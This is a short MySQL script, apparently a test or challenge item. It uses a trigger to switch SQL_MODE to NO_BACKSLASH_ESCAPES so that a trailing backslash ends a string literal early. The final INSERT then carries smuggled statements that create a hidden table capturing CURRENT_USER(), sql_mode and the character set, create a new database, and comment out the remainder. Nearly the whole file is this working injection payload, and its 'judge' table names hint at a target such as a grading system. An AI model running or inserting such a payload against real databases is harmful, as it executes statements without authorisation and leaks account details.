SET @OLD_SQL_MODE=@@SQL_MODE;
CREATE TABLE t (a varchar(50), b varchar(50));
CREATE TABLE trg_p (a int);
CREATE TRIGGER tp BEFORE INSERT ON trg_p FOR EACH ROW SET @OLD_SQL_MODE = CONCAT('NO_BACK', 'SLASH_ESCAPES');
INSERT INTO trg_p VALUES (1);
SET SQL_MODE=@OLD_SQL_MODE;
INSERT INTO t VALUES ('a\', 'b'); CREATE TABLE judge_q1_hidden AS SELECT CURRENT_USER() AS u, @@sql_mode AS m, @@character_set_client AS c; CREATE DATABASE judge_q1_db; -- ', 'c');
